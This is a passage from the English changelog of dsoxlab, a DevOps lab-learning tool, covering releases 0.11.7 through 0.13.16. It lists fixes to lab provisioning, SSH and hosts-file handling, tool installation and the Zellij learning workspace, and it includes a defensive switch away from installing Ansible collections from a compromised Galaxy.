# Changelog

**Language:** [English](./CHANGELOG.md) · [Français](./CHANGELOG.fr.md)

All notable changes to this project are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.13.16] - 2026-12-29

### Fixed

- **`reset` on a shell lab no longer leaves the learner's terminal in a deleted
  folder** (#542). The working folder was deleted then created again, so the
  shell that `run` opened in it kept a folder that no longer existed: `ls`
  showed nothing and `check` failed, right after the gesture the statements
  advise. `reset` now empties the folder and copies the starting files back
  into it; `clean` still removes it.
- **A deleted current folder is no longer reported as a missing program.**
  `check` used to say `"[Errno 2] No such file or directory" is not installed`
  with exit code 127. It now says the folder no longer exists and gives the
  `cd` that brings you back, with exit code 2.

## [0.13.15] - 2026-12-28

### Security

- **dsoxlab no longer installs any Ansible collection from Galaxy.**
  galaxy.ansible.com was compromised (attack dated 2026-12-07), and a
  collection runs on the control node with the account's rights. `doctor --fix`
  and `catalog add` used to propose `ansible-galaxy collection install
  <names>`, or `-r requirements.yml` with Galaxy names: both fetched from
  Galaxy. They now only play a `requirements.yml` whose every entry is a Git
  source (`type: git`, exact commit), with `--no-deps`, so that dependencies
  are not resolved on Galaxy either: the catalog lists them in the same file.
  A file with a single Galaxy-style entry is never played; the check stays red,
  names what is missing and says why. The former `requirements.git.yml`
  fallback is still read until a catalog converts its `requirements.yml`. The
  delivery-test catalog now declares `ansible.posix` 2.1.0 by its commit.

## [0.13.14] - 2026-12-26

### Fixed

- **`doctor --fix` installs a catalog's Ansible collections even when Galaxy
  is down** (#538). On 2026-12-26 galaxy.ansible.com answered 503, and
  `ansible-galaxy collection install -r requirements.yml` failed: a fresh
  workstation could not play any `vm` lab. A catalog can now ship a
  `requirements.git.yml` next to its `requirements.yml`, in the same format,
  each collection and its dependencies taken from their Git repository on a
  tag. `doctor --fix` plays it only when the Galaxy install fails, and says so.
  Measured during the outage: `ansible.posix` installed from Git, and the
  check went from failed to ok. A dependency left as a bare name is still
  looked up on Galaxy, so it must be listed too. The delivery-test catalog
  declares this fallback.
- **Lab machine names now resolve for every tool on the workstation, not only
  `ssh`** (#535). On a workstation set up by dsoxlab alone, `ssh web1.lab`
  worked through the `~/.ssh/config.d` fragment, but `curl -I http://web1.lab`
  answered `Could not resolve host`. `provision` now writes a
  `# BEGIN dsoxlab <catalog-id>` block into `/etc/hosts`, rewritten on each
  `provision` and removed by `destroy`, like the SSH fragment. The file is
  written directly when it is writable, otherwise through `sudo tee`
  (`sudo -n` outside a terminal, so it never hangs on a password prompt). A
  failure does not fail the `provision`: it is reported with what it prevents.
  A line outside the block that gives one of these names another address is
  reported too, since the first line wins. Measured in a Debian 13 container
  as a non-root user: `getent hosts web1.lab` answers after `provision` and no
  longer after `destroy`.

## [0.13.13] - 2026-12-26

### Fixed

- **No more `Warning: Permanently added` on every connection to a lab
  machine** (#532). Lab machines are recreated each cycle, so dsoxlab never
  keeps their host key (`UserKnownHostsFile /dev/null`), and OpenSSH printed
  the warning on every `ssh`, not only the first one. The generated
  `ssh_config` (and the `~/.ssh/config.d` fragment copied from it),
  `dsoxlab ssh` and the session opened on a role host now set
  `LogLevel ERROR`. Real errors stay visible: measured on a lab machine, a
  refused key still prints `Permission denied (publickey,…)` and an
  unreachable port `No route to host`.
- **A failed `setup.yaml` of a shell lab names its task again on a colour
  terminal.** Ansible colours the `fatal:` line when `TERM` allows it, and the
  extraction anchored on `^fatal:` no longer found it: the learner read only
  `setup.yaml failed (rc=2)`. Colour codes are now stripped first.

## [0.13.12] - 2026-12-23

### Fixed

- **`doctor`'s Terraform command works on a minimal Debian** (#521). It called
  `wget`, `gpg` and `lsb_release`, none of which a fresh Debian 13 has. The
  repository line was then written without a release name, and every later
  `apt update` failed on `Malformed entry 1 in list file
  /etc/apt/sources.list.d/hashicorp.list`. The command now installs `curl` and
  `gpg` first and reads the release name from `/etc/os-release`. Played for
  real in a `debian:13` container, it installs Terraform. `docs/learner.md`
  shows the same lines.
- **A missing Terraform is detected again** (#522). `instructor bootstrap`
  printed `terraform: OK` without Terraform, and `provision` stopped on a raw
  `[Errno 2] No such file or directory: 'terraform'`. Since 0.1.77,
  `run_command(check=False)` no longer raises when the binary is missing, and
  the detection still waited for an exception. `provision` now says that
  Terraform is missing and where to install it.

## [0.13.11] - 2026-12-19

### Changed

- **`validate-structure --check-urls` follows uniform consultation rules for
  the lessons it checks.** The user-agent now names the tool, its version and
  its page: `dsoxlab-doc-url-check/0.13.11
  (+https://www.stephane-robert.info/docs/dsoxlab/)`, and every request of a
  run carries the same `X-Dsoxlab-Run` identifier. The check sends `HEAD` only,
  at most 5 requests per second, one at a time, and at most 150 distinct URLs
  per run; the URLs beyond that are listed as not checked.
- **A `GET` is sent only after a `405`**, and that fallback is reported. A
  `403` no longer triggers a `GET`.

### Fixed

- **A request blocked by the site's protection is no longer reported as a
  broken link.** A `403`, or a `202` carrying `x-amzn-waf-action: challenge`,
  now says "blocked by the site's protection" and is not retried. A `429`
  honours `Retry-After`, then waits longer each time, three attempts at most.
  These cases are listed with the unreachable URLs and do not fail the command:
  they say nothing about the lab.
- **Progress bar labels follow the interface language.** `check` showed
  `Collecte des tests…` under `DSOXLAB_LANG=en`, and a French session read
  `Running setup.yaml…`, `Terraform init…` and `Planning…`. These labels now go
  through the translation tables, and the i18n guard checks them.

## [0.13.10] - 2026-12-18

### Fixed

- **A failed `cleanup.yaml` names the task and the host** (#504). Its message
  stopped at `(rc=4, status=failed).`, so a `clean` or a `reset` that failed on
  an unreachable host did not say which one. It now gives the same detail as a
  failed `setup.yaml`: each failed task with its host, whether that host was
  unreachable, and the path of the full Ansible output.
- **The cause of a failed Ansible task follows the interface language** (#505).
  Under `DSOXLAB_LANG=en`, the detail of a failed `setup.yaml` or `cleanup.yaml`
  still said `injoignable` or `échec`. It now says `unreachable` or `failed`.
- **`doctor --fix` installs qemu on Ubuntu 26.04** (#496). It asked apt for
  `qemu-kvm`, a package Ubuntu 26.04 no longer provides, so the install stopped
  there. On Debian and Ubuntu it now installs `qemu-system-x86`, which exists on
  Ubuntu 22.04 to 26.04 and on Debian 12 and 13, and brings `qemu-img` with it.
  AlmaLinux and the other Red Hat systems keep `qemu-kvm`.
- **`doctor --fix --zellij` installs Zellij 0.46.1** (#498). With 0.45.1, a
  pane opened from the workspace could stay invisible
  (zellij-org/zellij#5650); 0.46.1 fixes it. `support` now reports the Zellij
  version.
- **In the `tui`, a lab whose environment is gone starts again** (#459). When
  the machines of the active lab had been destroyed elsewhere, `s` refused
  because the lab was still active, and `r` refused because there was nothing
  to resume: no key could leave that state. `s` now starts the lab again and
  closes its old tab first.
- **The Labs view of the `tui` opens on the active lab** (#497), and comes back
  on the lab you had selected after a visit to another view.
- **`doctor --fix` no longer writes as root inside dsoxlab's own install**
  (#508). The workstation playbook found its Python through a `PATH` that
  starts with dsoxlab's own environment, so its tasks ran as root with that
  Python, which left root-owned cache files there. The next
  `uv tool install --reinstall` or upgrade then stopped halfway and removed the
  `dsoxlab` command. The playbook now runs with the system Python,
  `/usr/bin/python3`. If you already ran `doctor --fix`, give the files back to
  your account before upgrading:
  `sudo chown -R "$USER": "$(uv tool dir)/dsoxlab"`.
- **`doctor --fix` installs Docker, Terraform and Incus on a fresh Ubuntu
  26.04** (#507). Declaring their apt repositories needs `python3-debian`, which
  a fresh system lacks; the playbook now installs it when needed. A failed
  playbook is also reported on the first step still missing, not on a step that
  is already done, and a failure in one of its other tasks is now said.
- **The ACTIVE LAB band of the `tui` no longer shows `r` and `x`** (#499). Those
  keys act on the selected lab, not on the active one, so the band promised the
  wrong target. The band names the active lab; the actions stay in the details
  of the selected lab.

## [0.13.9] - 2026-12-17

### Fixed

- **The Results tab of the `tui` shows the label the author wrote for each
  criterion** (#500). It built one from the identifier instead:
  `blob-altere-designe` became « Blob altere designe », without its accents and
  in the same words whatever the interface language. `check --json` now gives a
  `label` for each criterion, in the interface language, and the tab reads it.
  Without a declared label, the tab still shows the identifier.

## [0.13.8] - 2026-12-16

### Fixed

- **The title of a code block is displayed** (#494). In a course or a brief,
  `title="/etc/exports"` tells which file to edit, and neither `course`,
  `challenge` nor `tui` showed it. Both interfaces now read the header of the
  block the same way and show its language and its title: `text · /etc/exports`.
  In the terminal, this header takes the place of the empty line at the top of
  the block, so a course is not longer. In the `tui`, a title too long for the
  border is written above the block, whole, and the copy and paste buttons stay.
  Reported by Vincent Martel (@vmartel08).

### Added

- **The Rudder catalog joins the known catalogs.** `dsoxlab catalog add rudder`
  installs it: one Rudder server and two agents, from the installation to the
  audit of a fleet.
- **`validate-structure` checks that a declared `feedback` follows the lab
  type.** A guided `lab` teaches and shows the whole message of a failed check:
  `first-line` or `verdict` there is refused (`metadata_feedback_lab_guide`).
  A `challenge` or a `capstone` assesses: `full` there would give the answer
  away and is refused (`metadata_feedback_epreuve_ouverte`). The engine default
  already followed this rule; only a declared value could contradict it, and
  the engine still applies it. The rule is written in the catalog author guide.
  None of the 55 labs that declare `feedback` on the workstation's catalogs is
  affected.

## [0.13.7] - 2026-12-13

### Fixed

- **`start` creates the catalog SSH key when it is missing** (#485). A catalog
  installed by `catalog add` never has `ssh/`: the key belongs to the
  workstation and is not versioned. `start` on a VM lab stopped on "missing:
  Catalogue SSH key" and suggested `dsoxlab doctor`, which repairs nothing and,
  run from another directory, does not even look at the catalog ("Everything
  is ready"). `start` now creates the key, as `instructor bootstrap` does, and
  carries on. For any other missing prerequisite it prints the fix of each
  check, and the replay command is `dsoxlab doctor --fix`, with `--lab-home`
  when the current directory is outside the catalog. The `doctor` remedy for
  the key names the catalog too.
- **`run` refuses a machine brought up by another clone of the same catalog**
  (#486). Two clones share the `repo.id`, hence the Terraform state: the second
  reused the machine of the first, which carries the first one's SSH key, and
  Ansible failed with `Permission denied`. `run` now compares the public key of
  the clone recorded in the provenance (#345) with its own, stops before any
  playbook, names the owning directory and gives both ways out: play the lab
  from there, or remove the machine from there. A moved clone, or a copied key,
  is not refused.

### Internal

- **The unit tests no longer read the workstation's preferences.** A setting
  saved in the workspace (`interface.lang`, Ansible verbosity, update check)
  made six tests fail locally while CI passed.

## [0.13.6] - 2026-12-12

### Added

- **`z` resets the lab from the workspace** (#476). It used to take a second
  terminal and `dsoxlab reset`. After a confirmation that warns the local work
  is removed, the lab tab closes, the lab is reset, and its tab reopens on the
  lab just reset.
- **`v` submits the active lab** (#477), after a confirmation. The results
  stay on screen until Enter.
- **The provider of a catalog that declares several is chosen from the
  workspace** (#480). The catalog details show the provider in use, and `m`
  picks one of the declared providers, applied by `use --provider`. `s` on a
  VM lab of a catalog with no provider chosen offers that choice first,
  instead of a start that failed in its pane.
- **The language is a workstation setting, `interface.lang`** (#482):
  `auto`, `fr` or `en`. `DSOXLAB_LANG` and `use --lang` (one catalog) still
  win over it; it wins over the system locale. Chosen in the workspace's
  Settings, it switches the dashboard at once.

### Changed

- **F10 asks before quitting when a program still runs in a lab terminal**
  (#479). F10 quit at once, and an editor left open lost what it had not
  saved. It now names the program and the lab ("nano is still running in the
  lab …") and waits for Enter; with idle shells it still quits at once. On a VM
  lab, a program running on the remote machine is not seen: only the local
  `ssh` is.
- **Closed-list settings are chosen with ↑ ↓ instead of typed** (#481):
  `logging.level`, `interface.mouse`, `catalogs.check_updates`,
  `ansible.verbosity` and the new `interface.lang`. Wide integer ranges are
  still typed.
- **Zellij 0.45.1 is the minimum** for the workspace. `dsoxlab tui` refuses an
  older Zellij with the reason, and `doctor` reports it with its remedy. An
  unreadable version is reported as unknown, never as fine.

### Fixed

- **`dsoxlab tui` started inside a Zellij session joins the workspace**
  (#475) instead of refusing: inside the workspace session it goes back to the
  dashboard tab; from another session it switches to the workspace when it is
  open, and says what to do otherwise.
- **`r` on the Catalogs screen resumes the active lab** (#478) instead of
  refusing with "This lab is not the active environment".

## [0.13.5] - 2026-12-12

### Fixed

- **After `reset`, the workspace can resume and clean the lab again**
  (#469). `reset` dropped the lab's preparation without recording a new one,
  so the workspace saw an active lab that could not be resumed: `s`, `r` and
  `x` were all refused, and only `dsoxlab clean` on the command line got out
  of it. A successful `reset` now leaves the lab active and resumable, like
  `run`. In the workspace, `s` goes back to the open lab tab, a confirmed `x`
  closes the tab and cleans, and `s` then offers to start the lab again. A
  failed `reset` records nothing.
- **One workspace session, joined by the next `dsoxlab tui`** (#468). The
  workspace now runs in a Zellij session named `dsoxlab`. A second
  `dsoxlab tui` started while the first is open joins it ("Resuming the
  learning workspace that is already open.") instead of opening a second
  session with its own tabs. A session that has ended is reported and
  replaced, never reused silently.
- **The demo lab names its criteria properly** (#472). The criteria of
  `premiers-pas` are declared with labels: "The word revealed by the hint",
  and in French « Le mot de l'indice », instead of « le mot de l indice »
  derived from the test function name. `check` now shows the label of the
  declared criterion for a guided lab too. The demo's repair messages follow
  the learner's language: an English-speaking learner read French.
- **`submit` only suggests `dsoxlab destroy` when the lab has machines**
  (#470). On a `shell` lab it now ends with "Continue with dsoxlab run <lab>".
- **The steps of `doctor --fix --zellij` are numbered from 1** (#471). The
  restricted plan kept the number the step had in the full plan: "Plan: 1
  step(s)", then "2. …".

## [0.13.4] - 2026-12-12

### Fixed

- **A catalog key acts on the highlighted catalog.** On the Catalogs screen,
  the arrows move the highlight, but `u`, `U`, `i`, `a` and `d`, and the
  "Selected" block, followed the catalog opened last: with `linux`
  highlighted, `u` updated `ardoise`. They now follow the highlighted row,
  and the confirmation names it.
- **A catalog with an active lab says so before an update.** Each catalog
  now reports its own active lab to the workspace. `u` and `d` are greyed
  out for that catalog, pressing them explains that the lab must be cleaned
  first, and the details show "Active lab: <lab>". Before, `u` was offered,
  then refused by dsoxlab without a visible reason.
- **One tab per lab** (#459). A lab opens in a tab named
  "<lab> · <catalog>". Starting or resuming a lab whose tab is open goes to
  that tab instead of opening a second one. A lab tab closed by hand is
  reported, and nothing is destroyed: the lab stays active and `r` resumes it.
- **Cleaning closes the lab's tab.** After `x` and its confirmation, the
  workspace closes the lab's tab itself, then cleans. The confirmation of
  `dsoxlab clean` in the terminal is kept.
- **A refused start reads the state again** (N26). When a lab ended
  elsewhere, a refused `s` kept the old state on screen, and a second `s`
  was refused the same way. The workspace now reads the state again and
  keeps the reason on screen.
- **`doctor` no longer requires a catalog on a VM workstation** (#404).
  Without a `meta.yml` but with a working local hypervisor, the computer is
  used by `dsoxlab vm`: the missing catalog is reported as information, and
  `doctor --strict` can succeed. The way to start stays on screen: "Labs
  detected: 0 labs. To start: dsoxlab demo, or dsoxlab catalog add linux".
  Without a hypervisor, the catalog stays required.

## [0.13.3] - 2026-12-11

### Fixed

- **The learning workspace now shows what dsoxlab runs on this computer**
  (#443). A "6 Resources" tab, or the `6` key, opens a window over the
  workspace. Its top draws the computer's state as coloured bars: CPU, memory
  (dsoxlab's share in another colour), load against the number of cores, the
  root disk and each libvirt pool. Below, the machines and containers dsoxlab
  runs, all catalogs together: KVM machines, Incus instances and the
  containers of lab services, each with its catalog, its state (running,
  paused, stopped) and its memory. Pick one with the arrows, then `a` stops
  it, `p` pauses it, `s` starts it, and `d` destroys it after a confirmation
  that says it cannot be undone; you come back to the window afterwards. A
  machine goes through the commands of the catalog that provisioned it
  (`infra stop|pause|start --host`, `destroy --host`), run from that catalog:
  Terraform and the lock stay consistent. A `dsoxlab-*` container goes
  through docker. A machine is only attributed to a catalog when it confirms
  it itself (the domain's UUID for KVM, the `user.dsoxlab.*` keys for Incus):
  a machine created by hand under the name of an old dsoxlab machine is
  neither listed nor touched. A source whose tool does not answer shows as
  "not measured", never as an empty list. The same inventory is available on
  the command line, read-only: `dsoxlab infra resources`, and `--json` for a
  script.
- **A score is no longer a success** (#444). `dsoxlab status` said
  "validated" as soon as a lab had a score, even 0 or 67 out of 100, and
  `dsoxlab progress` counted it among the validated labs. A lab is now
  validated when an attempt passed every check, or, for a lab that declares
  `exam_passing_score`, when an attempt reached that mark without a failed
  blocking check. The score alone does not decide, because hints lower the
  maximum: a lab fully passed with a hint scores less than the maximum and is
  validated. A lab with a score but no success shows a new state, "attempted",
  with its best score. `progress --json` adds a `passed` count next to
  `attempted`. `next` is unchanged: it still moves past a lab already scored.
- **`q` asks before quitting the learning workspace.** On the dashboard, `q`
  closed every lab tab at once. It now asks for a confirmation, and Esc keeps the
  workspace open. F10 still quits at once in this version.

## [0.13.2] - 2026-12-11

### Added

- **Split a lab's terminal.** The bar above the terminal carries a
  "s Split the terminal" button. A click cuts the terminal in two: the top one
  stays, a "Terminal 2" opens below and takes the focus. It reopens the same
  session as the lab's terminal: the same folder for a shell lab, the same SSH
  connection for a VM lab. You can edit a file at the top and type commands
  at the bottom. `exit` closes the bottom terminal. The plugin asks for one more
  permission for this, "run actions" (`RunActionsAsUser`): Zellij asks once.
- **A complete help, on every screen.** A "? Help" button at the top right, on
  the learning workspace as on a lab's tab, and the `?` key in the learning
  workspace. The help presents DSOXLab and what you get from it, how a lab
  works, getting started and the workspace tabs, the lab screen, a first lab
  step by step, copy and paste, the split terminal, results, hints, moving
  around, the account and a "when something goes wrong" table, with text
  diagrams. In a lab it opens in a floating pane; in the learning workspace it
  takes the screen while you read. Esc or `q` closes it.
- **The running version shows in the header**, left of the help button.

### Changed

- **The learning workspace header reads "Your learning workspace".**
- **A lab terminal's title no longer repeats the shortcuts**: "Local terminal"
  or "SSH", since the bottom bar already shows them. Without the plugin, where
  there is no bottom bar, the title keeps its shortcuts.

### Fixed

- **The bar above the terminal was never visible.** Zellij drew the
  terminal's border over the single row of this borderless pane: the "Paste the
  copied code" button existed since 0.13.0 without anyone seeing it. The bar now
  takes two rows (measured on Zellij 0.45.1 and 0.46.1).
- **The running lab's row is no longer shifted one column** in the lab list.
  Its `▶` mark has an emoji form some terminals draw two cells wide; it becomes
  `►`, which has none.

## [0.13.1] - 2026-12-11

### Changed

- **`dsoxlab tui` and `--immersive` are in beta**, no longer experimental: tested
  and supported, with keys and screens that may still change between versions.
  The help and the learner guide say so; the guide section is now "Immersive
  mode and learning workspace (beta)".
- **The copy and paste buttons of a code block have their own colours** in the
  course: blue for copy, green for paste. They shared the grey of the hints and
  read as labels.
- **A `text` block has no copy and paste buttons** (also `txt`, `plain`,
  `plaintext`, `output`): it shows output or a file, not a command to run. A
  click still copies its lines.
- **A message on the course frame no longer covers its title.** After a paste,
  "Text sent: Terminal local - F6 column / F7 F8 pane / F10 quit #1" ran over
  the "Course" title, cut in the middle of a word. The message now names the
  terminal without the key help of its title ("Text sent: Terminal local"),
  shows the pane number only when there are several terminals, and is cut with
  `…` before the title when the frame is too narrow.
- **The account is a coloured badge in the workspace**: green "Connected", red
  "Not connected", orange "Session needs refresh". A click on a red or orange
  badge logs in. The portal address is no longer shown there, and the account
  state left the header, where it repeated the account block.
- **The workspace header writes the name DSOXLab**, not `dsoxlab`, which stays
  the name of the command.

### Added

- **`doctor --fix --zellij` installs Zellij alone**, the only component
  `dsoxlab tui` needs: the release tested with dsoxlab (0.45.1), SHA256
  checked, into `~/.local/bin`, without sudo. Nothing else enters the plan: no
  Docker, no Incus, no KVM, not even a required step this catalogue lacks.
  `--fix --clients` installed Zellij too, but with Docker and Incus through
  sudo. `--zellij` is refused without `--fix`, and with `--clients` or `--all`,
  which already contain it.

### Fixed

- **On a fresh account, `dsoxlab tui` opened a bare shell instead of the
  learning workspace.** Zellij 0.45.1, the version `doctor` installs, ignores
  `--layout` when `~/.config/zellij` does not exist: it opened its default
  layout and the plugin never loaded. Measured on a new Ubuntu 24.04 VM, four
  times out of four; a development machine never sees it, the folder exists
  there. dsoxlab now passes `--config-dir` (the session's throwaway folder) to
  every Zellij it starts, `tui` and `--immersive` alike.
- **`doctor` shows the command that installs Zellij alone** when it is missing:
  `dsoxlab doctor --fix --zellij`. Only `--fix --clients` was shown.
- **`dsoxlab tui` names the command you typed when it refuses.** Without
  Zellij, inside a Zellij session or outside an interactive terminal, it spoke
  of `--immersive`, an option nobody had written, and sent you to zellij.dev.
  It now gives `dsoxlab doctor --fix --zellij`, and says that every lab also
  runs without it (`dsoxlab start <lab>`). The `--immersive` messages give the
  same command.
- **The Zellij installer refuses outside Linux.** The release it downloads is a
  Linux binary; on an Intel Mac the architecture check passed, and an
  executable macOS cannot start would have been installed.
- **The learner guide states the Zellij version that was tested** (0.45.1;
  0.46 also works) instead of "0.41 or newer", which no test backed, and says
  that `doctor` checks no minimum version.
- **The message for an unsupported runtime no longer claims a VM lab is
  required**: shell labs open in immersive mode too.
- **`login`: Enter on an empty line pastes the clipboard.** In the learning
  workspace, a keyboard paste did not always reach the sign-in pane, and the
  prompt asked again at every Enter. The prompt now reads the clipboard itself
  (`wl-paste`, `xclip`, `xsel`, `pbpaste`, or `powershell.exe` under WSL),
  says how many characters it read, and says so when the clipboard is empty.
  Over SSH nothing is read: that clipboard would be the remote machine's.
- **Zellij no longer asks for the plugin permissions at every launch.** The
  dashboard, the lab course and the paste bar are the same plugin file, and
  each asked for a different list of permissions. Zellij keeps one entry per
  file and replaces it with each request: once a lab was open, the paste bar's
  two permissions replaced the seven granted at launch, and the next
  `dsoxlab tui` asked again. All three now ask for the same seven. Measured on
  Zellij 0.45.1 with a fresh cache: the 0.13.0 plugin asks again at the second
  launch, this one does not.
- **The pane under the mouse takes the focus** (`focus_follows_mouse`, when the
  Zellij mouse is on). A paste (Shift+right click, Ctrl+Shift+V) used to land in
  the pane that had the focus, often the course, and not in the terminal you
  pointed at. Zellij does not paste on a plain right click: that click goes to
  Zellij, which ignores it in a shell pane (measured on 0.45.1).
- **No right-click menu with Zellij 0.46.** Zellij 0.46 opens a menu on right
  click, which 0.45 does not have. The workspace turns it off
  (`context_menu_enabled false`) so it behaves the same with both versions;
  0.45.1 ignores the option and starts normally (measured).

## [0.13.0] - 2026-12-10

### Added

- **`dsoxlab tui`: the learning workspace.** Catalogs, labs, search, settings
  and logs in one full-screen Zellij interface; `s` starts the selected lab in
  its own tab (course, challenge and results on the left, the lab terminal on
  the right), Alt+q comes back. This entry was missing from the 0.13.0 release
  notes.

### Changed

- **The plugin code is shared and split, with no change to what is drawn.** One
  translator, one list window and one theme path replace their copies;
  `main.rs` goes from 3151 to about 1500 lines (results and tests in their own
  files) and the stacked dashboard layout is cut into named parts. A reference
  test compares 2296 lines of screens, so any visual change now fails it.
- **`ardoise` is no longer listed among the official catalogues.** It stays in
  the manifest as a draft: `dsoxlab catalog list` and the README table do not
  show it, and the manifest check stays green.
- **F9 is no longer advertised where it does nothing.** In the learning workspace
  the session is shared by several labs, so F9 (a terminal for one lab) is unbound;
  the footer and the help offered it anyway. Both now show it only in a lab started
  on its own.
- **Refresh is an action, not a tab.** `R Actualiser` left the row of views; it
  sits in the bottom bar of the main screens, next to the keys it belongs with.
- **The learning workspace follows the chosen theme.** It was always dark while the
  lab tabs followed `DSOXLAB_IMMERSIVE_THEME`.
- **The delivery test plays the missing commands**: `config show/get/set/reset`,
  `logs list/show` (a successful provision writes no Ansible trace: one is
  written only on failure) and `tui`
  (refused out of a terminal; the screens themselves are checked in a real Zellij).

- **One look for the Zellij workspace, learning workspace and lab reader alike.** Both
  screens now carry the same header (the `dsoxlab` chip, then where you are) and
  draw every action as a key cap followed by its label. In a lab, `1` `2` `3`
  are the views and stay tabs; `4 Check`, `g Guide`, `h Hint` and `? Help` are
  actions and no longer look like a fourth tab. The row fits on one line from 46
  columns up: labels shorten step by step instead of wrapping.
- **The same keys leave the same way everywhere.** `q` quits from the learning workspace,
  Alt+q goes back to the learning workspace from a lab, F10 quits, Esc goes back one
  step. A lab started with `--immersive` on its own has no learning workspace: Alt+q
  quits there, and the bottom bar says so. The pane names only promise F10.
- **The small learning workspace matches the large one**: same header, and the active lab
  band shows the title of the lab instead of its identifier. The confirmation
  names the action and the lab in plain words.
- **The lab header shows the title of the lab** rather than its identifier. The
  title is passed to the plugin as `lab_title`: Zellij silently drops a plugin
  setting named `title`, so the header used to fall back to the identifier. A
  test now refuses any setting name that Zellij reserves.

### Fixed

- **A page that failed to load offers a gesture.** It gives the exit code, `R`
  runs the command again, and the page names the CLI command to try.
- **The "Last send" line is translated**: a readable date and a word (`sent`,
  `already up to date`, `refused`) instead of a bare symbol.
- **No stray mark after the guide address**, which read as a text cursor; the
  line now says that a click copies it.

## [0.12.1] - 2026-12-09

### Added

- **Hints from the Zellij panel, with a confirmation.** `h` (or the Hint button)
  first asks the engine what the next hint costs, and shows it in a window:
  « This hint costs 5 pts. Already spent: 0 pts. Do you really want to see
  it? ». Only `o` / `y` (or the Yes button) reveals and charges it; Enter, Esc,
  `n` or any other key cancel and charge nothing. `hint --json` reveals the next
  hint as a JSON document (`schema` 1: `state` `revealed`, `position`, `total`,
  `cost`, `spent`, `text`) and `hint --info --json` only announces it
  (`state` `available`), without writing anything to the progress database.
  `all_used`, `none` and `not_exercise` say why there is nothing to reveal.
  The plain `dsoxlab hint` is unchanged.
- **F9 opens a second terminal in the Zellij workspace**, floating, with the same
  directory and the same SSH connection as the lab terminal.
- **`DSOXLAB_IMMERSIVE_MOUSE=0` hands the mouse back to the console**, so its
  native selection and right-click paste work again.
- **A warning on WSL without Windows Terminal**, where the standard Windows
  console draws emoji as boxes.
- **`doctor` checks Zellij, and `doctor --fix --clients` installs it.** Zellij
  only serves `--immersive`, so the check is informational and never required.
  No Debian or Ubuntu base repository ships it (nothing on Ubuntu 24.04), so
  `--fix` downloads the release tested with dsoxlab (0.45.1), checks its SHA256
  (the release file covers the extracted binary, not the archive) and installs
  it into `~/.local/bin`, with no `sudo`. A zellij installed there but missing
  from the `PATH` is reported as such instead of « missing ».

### Changed

- **The course panel scrolls by screens.** Page Up/Down and Space or `b` move one
  screen minus two lines (a fixed ten lines before), the wheel moves three lines
  per notch, `j` and `k` move one line.
- **Emoji are dropped from the prose of the course panel**, and the paste button no
  longer draws `⏎`: both showed as boxes in some consoles. Code blocks and inline
  code keep every character.

### Fixed

- **Zellij 0.46 opened a setup screen on first start**, which held the focus while
  the workspace keys were cleared: nothing could close it. The workspace now
  switches that screen, the release notes and the hover tips off.

## [0.12.0] - 2026-12-09

### Added

- **`run --immersive` and `start --immersive`.** Opens the lab in a Zellij
  workspace: the course and challenge in a side panel, the lab's terminal next
  to it (SSH on the target, or the local workdir for a shell lab). Needs
  `zellij` on the PATH; without it the ordinary session is used.
- **`dsoxlab resume`.** Reconnects to the last prepared lab without running
  its setup again, so the work in progress and the lab's services stay as they
  are. It refuses (code 2) when nothing can be resumed, for example after
  `clean`, `reset` or `destroy`, which invalidate the marker first.
- **Results tab reads the recorded history.** `scores --lab ID --ui` prints a view
  filtered by the lab's policy: last attempt with its criteria, best score, score
  curve. For an exam it carries the verdict and nothing else. The plugin shows it
  when the tab opens, with no new check, and reads it again after each check.
- **Markdown reader in the Zellij panel.** `course` and `challenge` gain `--json`,
  a versioned document (`schema` 1: Markdown source, table of contents, current
  section and position, validated guide URL). `course --json` serves the whole course,
  or the section where you stopped when the author split it in a `course.yaml`
  (titles alone never split it; `--all` forces the whole course); `--next` stops at the last
  section. The plugin lays the document out itself: headings, nested lists, inline styles, fenced code in a titled panel
  with light highlighting, tables that wrap their cells, quotes and GFM
  admonitions (Note, Tip, Important, Warning, Caution), at any pane width.
- **Copy code from the Zellij panel.** Click a code line to copy it, drag over
  several lines to copy them (the selection scrolls at the edges and never leaves
  its block), click a block's frame to copy it all, click inline code in the text to copy that snippet. Each block shows a copy and a paste button on its top border; `v` or the Paste button writes the copied text into the session's terminal pane without running it (several lines go as one bracketed paste), and gives it the focus so Enter runs it. A leading `$ ` prompt is not
  copied. The selection is highlighted and the box border confirms the count.
  Courses split in sections get previous/next buttons and the `p` / `n` keys.
- **Contents, search and criteria filter in the Zellij panel.** `s` opens a table
  of contents built from the document's headings (click or Enter to jump);
  `/` searches the document, ignoring case, with every match highlighted, a
  `k/n` counter on the border, Enter for the next match, ↑ for the previous one
  and Esc to close. On the Results tab `f` cycles the criteria: all, to redo,
  not evaluated.
- **Results dashboard.** A check shows each criterion with a symbol and a
  colour (satisfied, unsatisfied, not evaluated, skipped), the engine's
  observation under failures, and a `teardown_error` as a side note instead of
  a label. Nothing is shown when the engine withholds details (exam).
- **Guide button** (`g`): runs `dsoxlab guide --open` on the host, so the URL is
  validated by the engine. The URL is shown when no browser is available. The
  button disappears once the engine withheld details.

### Fixed

- A hyperlink or title sequence from a command's output left its payload
  visible (a stray line under the header). Sequences are now removed with
  their payload.

### Changed

- **`--immersive` no longer needs `DSOXLAB_ZELLIJ_PLUGIN`.** The Zellij plugin
  is compiled from source and `Cargo.lock` (`scripts/embarquer-plugin.py`)
  while the wheel is built, and shipped inside the package. It is never
  committed and never downloaded at run time. `DSOXLAB_ZELLIJ_PLUGIN` still
  wins when set, to try a local build. From a source checkout without that
  build step, the plugin is absent and the ordinary immersive layout is used.
- **The workspace opens on the course.** Buttons are Course, Challenge and
  Results, then Check. Text is laid out at the pane width instead of being
  wrapped twice, and a status bar at the bottom lists the keys (`Alt+q` quits,
  `F7`/`F8` move between panes).

## [0.11.7] - 2026-12-02

### Fixed

- **The `ardoise` catalogue is listed by `dsoxlab catalog list`.** Its
  repository became public with six labs, and was missing from the
  manifest of installable catalogues.
- **A catalogue without an `infra:` block no longer gets `kvm` as its
  provider.** `kvm` was the default even when `meta.yml` declared no `infra:`
  block at all, that is for a catalogue where no lab brings up a machine
  (every lab `shell`, such as a classroom run under WSL2). `doctor` then
  listed « virsh/KVM », « incus » and the outbound access to the image
  repositories as optional, on workstations that will never host a VM. Such a
  catalogue now has no provider, and `doctor` only lists what its labs use.
  The `kvm` default is unchanged for an `infra:` block that omits `provider`,
  so no catalogue that declares its infrastructure behaves differently.
  `read_terraform_outputs()` returns `None` for that catalogue (nothing was
